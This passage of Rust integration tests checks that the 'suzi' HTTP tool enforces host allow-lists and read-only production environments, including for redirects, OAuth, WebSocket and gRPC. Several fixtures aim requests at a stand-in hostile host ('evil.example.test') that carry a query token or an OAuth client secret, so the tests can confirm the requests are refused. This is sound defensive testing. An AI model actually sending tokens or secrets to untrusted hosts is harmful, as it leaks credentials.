        "[secrets.hosts]\napi = \"api.example.test\"\nbad-name = [\"api.example.test\"]\ndaily = [\"*\"]\n",
    );
    dir.write("api.http", "GET https://api.example.test/\n");
    let out = dir.suzi(&["check", "api.http", "--json"]);
    assert_eq!(out.status.code(), Some(2));
    let doc = json(&out);
    let errors = doc["errors"].as_array().unwrap();
    let text = serde_json::to_string(errors).unwrap();
    assert!(text.contains("must be an array"), "{text}");
    assert!(text.contains("bad-name"), "{text}");
    assert!(text.contains("wildcard"), "{text}");
}

#[test]
fn policy_struct_enforces_allow_hosts_and_read_only() {
    let allowed = suzi_http::policy::Policy {
        allow_hosts: Some(vec![
            "api.example.test".to_string(),
            "*.staging.example.test".to_string(),
        ]),
        ..Default::default()
    };
    assert!(
        allowed
            .check("https://api.example.test/v1", "GET", &names(&[]))
            .is_ok()
    );
    assert!(
        allowed
            .check("https://canary.staging.example.test/v1", "GET", &names(&[]))
            .is_ok()
    );
    let err = allowed
        .check(
            "https://evil.example.test/secret-path?q=1",
            "GET",
            &names(&[]),
        )
        .unwrap_err();
    assert!(err.contains("refused GET"), "{err}");
    assert!(err.contains("[policy] allow_hosts"), "{err}");
    assert!(err.contains("evil.example.test"), "{err}");
    assert!(
        !err.contains("secret-path") && !err.contains("q=1"),
        "{err}"
    );

    let empty = suzi_http::policy::Policy {
        allow_hosts: Some(Vec::new()),
        ..Default::default()
    };
    assert!(
        empty
            .check("https://api.example.test/", "GET", &names(&[]))
            .is_err()
    );

    let read_only = suzi_http::policy::Policy {
        read_only_environment: Some("prod".to_string()),
        ..Default::default()
    };
    assert!(
        read_only
            .check("https://api.example.test/read", "GET", &names(&[]))
            .is_ok()
    );
    let err = read_only
        .check("https://api.example.test/write", "POST", &names(&[]))
        .unwrap_err();
    assert!(err.contains("refused POST"), "{err}");
    assert!(err.contains("prod"), "{err}");
    assert!(err.contains("read-only"), "{err}");
    assert!(err.contains("read_only = true"), "{err}");
    assert!(
        read_only
            .check("wss://api.example.test/ws", "WEBSOCKET", &names(&[]))
            .is_err()
    );
    assert!(
        read_only
            .check("https://api.example.test/pkg.Svc/M", "GRPC", &names(&[]))
            .is_err()
    );
    assert!(
        read_only
            .check_dry_run("https://api.example.test/write", "POST", &names(&[]))
            .is_ok()
    );
}

#[test]
fn allow_hosts_blocks_disallowed_hosts_before_any_send_across_transports() {
    let dir = TestDir::new("allow-hosts");
    let server = LoopServer::start(None);
    dir.write("suzi.toml", "[policy]\nallow_hosts = [\"127.0.0.1\"]\n");
    dir.write("ok.http", &format!("GET {}/ok\n", server.base()));
    let out = dir.suzi(&["run", "ok.http", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(0),
        "stderr: {}",
        String::from_utf8_lossy(&out.stderr)
    );
    assert_eq!(server.hits(), 1);

    dir.write(
        "blocked.http",
        "GET https://evil.example.test/private?token=query-marker\n",
    );
    for args in [
        vec!["run", "blocked.http", "--json"],
        vec!["run", "blocked.http", "--dry-run", "--json"],
    ] {
        let out = dir.suzi(&args);
        assert_eq!(
            out.status.code(),
            Some(1),
            "{args:?} stderr: {}",
            String::from_utf8_lossy(&out.stderr)
        );
        let doc = json(&out);
        let error = doc["results"][0]["error"].as_str().unwrap_or("");
        assert!(error.contains("refused GET"), "{error}");
        assert!(error.contains("[policy] allow_hosts"), "{error}");
        assert!(error.contains("evil.example.test"), "{error}");
        assert!(!error.contains("query-marker"), "{error}");
    }

    dir.write(
        "oauth.http",
        &format!(
            "# @oauth client_credentials http://evil.example.test/token client_id=c client_secret=oauth-client-secret\nGET {}/ok\n",
            server.base()
        ),
    );
    for args in [
        vec!["run", "oauth.http", "--json"],
        vec!["run", "oauth.http", "--dry-run", "--json"],
    ] {
        let out = dir.suzi(&args);
        assert_eq!(
            out.status.code(),
            Some(1),
            "{args:?} stderr: {}",
            String::from_utf8_lossy(&out.stderr)
        );
        let doc = json(&out);
        let error = doc["results"][0]["error"].as_str().unwrap_or("");
        assert!(error.contains("[policy] allow_hosts"), "{error}");
        assert!(error.contains("evil.example.test"), "{error}");
    }
    assert_eq!(server.hits(), 1, "oauth refusal must not send");

    dir.write(
        "websocket.http",
        "WEBSOCKET ws://evil.example.test/ws\n\nhello\n",
    );
    let out = dir.suzi(&["run", "websocket.http", "--dry-run", "--json"]);
    assert_eq!(out.status.code(), Some(1));
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("WEBSOCKET"), "{error}");
    assert!(error.contains("[policy] allow_hosts"), "{error}");

    dir.write(
        "svc.proto",
        "syntax = \"proto3\";\npackage pkg;\nservice Svc { rpc Method (Req) returns (Req); }\nmessage Req { string value = 1; }\n",
    );
    dir.write(
        "grpc.http",
        "# @proto svc.proto\nGRPC http://evil.example.test/pkg.Svc/Method\n\n{\"value\":\"x\"}\n",
    );
    let out = dir.suzi(&["run", "grpc.http", "--dry-run", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(1),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("GRPC"), "{error}");
    assert!(error.contains("[policy] allow_hosts"), "{error}");

    let redirect = LoopServer::start(Some("http://evil.example.test/next"));
    dir.write("redirect.http", &format!("GET {}/start\n", redirect.base()));
    let out = dir.suzi(&["run", "redirect.http", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(1),
        "stderr: {}",
        String::from_utf8_lossy(&out.stderr)
    );
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("refused GET"), "{error}");
    assert!(error.contains("[policy] allow_hosts"), "{error}");
    assert!(error.contains("evil.example.test"), "{error}");
    assert_eq!(redirect.hits(), 1, "only the allowed hop may be sent");
}

#[test]
fn user_allow_hosts_is_stricter_and_show_reports_effective_policy() {
    let dir = TestDir::new("user-allow-hosts");
    let xdg = TestDir::new("user-allow-hosts-xdg");
    xdg.write(
        "suzi/config.toml",
        "[policy]\nallow_hosts = [\"*.example.test\", \"127.0.0.1\"]\n",
    );
    dir.write(
        "suzi.toml",
        "[policy]\nallow_hosts = [\"127.0.0.1\", \"localhost\"]\n",
    );
    let out = dir.suzi_with_xdg(&["config", "show", "--json"], &xdg.0);
    assert_eq!(
        out.status.code(),
        Some(0),
        "stderr: {}",
        String::from_utf8_lossy(&out.stderr)
    );
    let doc = json(&out);
    assert_eq!(
        doc["settings"]["policy"]["allow_hosts"],
        serde_json::json!(["127.0.0.1"])
    );
    assert_eq!(doc["settings"]["policy"]["read_only"], false);

    let server = LoopServer::start(None);
    dir.write("ok.http", &format!("GET {}/ok\n", server.base()));
    let out = dir.suzi_with_xdg(&["run", "ok.http", "--json"], &xdg.0);
    assert_eq!(
        out.status.code(),
        Some(0),
        "stderr: {}",
        String::from_utf8_lossy(&out.stderr)
    );
    assert_eq!(server.hits(), 1);

    let localhost = server.base().replace("127.0.0.1", "localhost");
    dir.write("local.http", &format!("GET {localhost}/local\n"));
    let out = dir.suzi_with_xdg(&["run", "local.http", "--json"], &xdg.0);
    assert_eq!(out.status.code(), Some(1));
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("[policy] allow_hosts"), "{error}");
    assert!(error.contains("localhost"), "{error}");
    assert_eq!(
        server.hits(),
        1,
        "project config cannot loosen the user policy"
    );
}

#[test]
fn read_only_environment_blocks_live_mutations_but_allows_get_and_dry_run() {
    let dir = TestDir::new("read-only-env");
    let server = LoopServer::start(None);
    dir.write(
        "suzi.toml",
        &format!(
            "[environments.prod]\nbase_url = \"{}\"\n\n[policy.environments.prod]\nread_only = true\n",
            server.base()
        ),
    );
    dir.write(
        "api.http",
        "# @name read\nGET {{base_url}}/read\n\n###\n\
         # @name write\nPOST {{base_url}}/write\n\n###\n\
         # @name download\n# @download out.bin\nGET {{base_url}}/download\n\n###\n\
         # @name token\n# @oauth client_credentials {{base_url}}/token client_id=client-id client_secret=oauth-client-secret\nGET {{base_url}}/oauth\n",
    );

    let out = dir.suzi(&[
        "run",
        "api.http",
        "--request",
        "read",
        "--env",
        "prod",
        "--json",
    ]);
    assert_eq!(
        out.status.code(),
        Some(0),
        "stderr: {}",
        String::from_utf8_lossy(&out.stderr)
    );
    assert_eq!(server.hits(), 1);

    let out = dir.suzi(&[
        "run",
        "api.http",
        "--request",
        "write",
        "--env",
        "prod",
        "--json",
    ]);
    assert_eq!(out.status.code(), Some(2));
    let err = String::from_utf8_lossy(&out.stderr);
    assert!(err.contains("read-only") && err.contains("prod"), "{err}");
    assert_eq!(server.hits(), 1, "blocked POST must not be sent");

    let out = dir.suzi(&[
        "run",
        "api.http",
        "--request",
        "write",
        "--env",
        "prod",
        "--dry-run",
        "--json",
    ]);
    assert_eq!(
        out.status.code(),
        Some(0),
        "stderr: {}",
        String::from_utf8_lossy(&out.stderr)
    );
    let doc = json(&out);
    assert!(doc["results"][0]["error"].is_null(), "{doc}");
    assert_eq!(server.hits(), 1);

    let out = dir.suzi(&[
        "run",
        "api.http",
        "--request",
        "download",
        "--env",
        "prod",
        "--json",
    ]);
    assert_eq!(out.status.code(), Some(2));
    let err = String::from_utf8_lossy(&out.stderr);
    assert!(err.contains("read-only") && err.contains("prod"), "{err}");
    assert_eq!(server.hits(), 1, "download must not be sent");

    let out = dir.suzi(&[
        "run",
        "api.http",
        "--request",
        "token",
        "--env",
        "prod",
        "--json",
    ]);
    assert_eq!(out.status.code(), Some(1));
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(
        error.contains("read-only") && error.contains("prod"),
        "{doc}"
    );
    assert_eq!(server.hits(), 1, "token exchange must not be sent");
    assert!(!dir.0.join("out.bin").exists(), "download must not write");

    let out = dir.suzi(&["run", "api.http", "--env", "prod", "--update-snapshots"]);
    assert_eq!(out.status.code(), Some(2));
    let err = String::from_utf8_lossy(&out.stderr);
    assert!(err.contains("read-only") && err.contains("prod"), "{err}");
    assert!(!err.contains("--dry-run"), "{err}");
}

#[test]
fn user_read_only_cannot_be_loosened_by_project_config() {
    let dir = TestDir::new("user-read-only");
    let xdg = TestDir::new("user-read-only-xdg");
    xdg.write(
        "suzi/config.toml",
        "[policy.environments.prod]\nread_only = true\n",
    );
    let server = LoopServer::start(None);
    dir.write(
        "suzi.toml",
        &format!(
            "[environments.prod]\nbase_url = \"{}\"\n\n[policy.environments.prod]\nread_only = false\n",
            server.base()
        ),
    );
    dir.write(
        "api.http",
        "# @name read\nGET {{base_url}}/read\n\n###\n# @name write\nPOST {{base_url}}/write\n",
    );
    let out = dir.suzi_with_xdg(
        &[
            "run",
            "api.http",
            "--request",
            "read",
            "--env",
            "prod",
            "--json",
        ],
        &xdg.0,
    );
    assert_eq!(
        out.status.code(),
        Some(0),
        "stderr: {}",
        String::from_utf8_lossy(&out.stderr)
    );
    let out = dir.suzi_with_xdg(
        &[
            "run",
            "api.http",
            "--request",
            "write",
            "--env",
            "prod",
            "--json",
        ],
        &xdg.0,
    );
    assert_eq!(out.status.code(), Some(2));
    let err = String::from_utf8_lossy(&out.stderr);
    assert!(err.contains("read-only") && err.contains("prod"), "{err}");
    assert_eq!(
        server.hits(),
        1,
        "project config cannot loosen user read_only"
    );

    let out = dir.suzi_with_xdg(&["config", "show", "--env", "prod", "--json"], &xdg.0);
    assert_eq!(
        out.status.code(),
        Some(0),
        "stderr: {}",
        String::from_utf8_lossy(&out.stderr)
    );
    assert_eq!(json(&out)["settings"]["policy"]["read_only"], true);
}
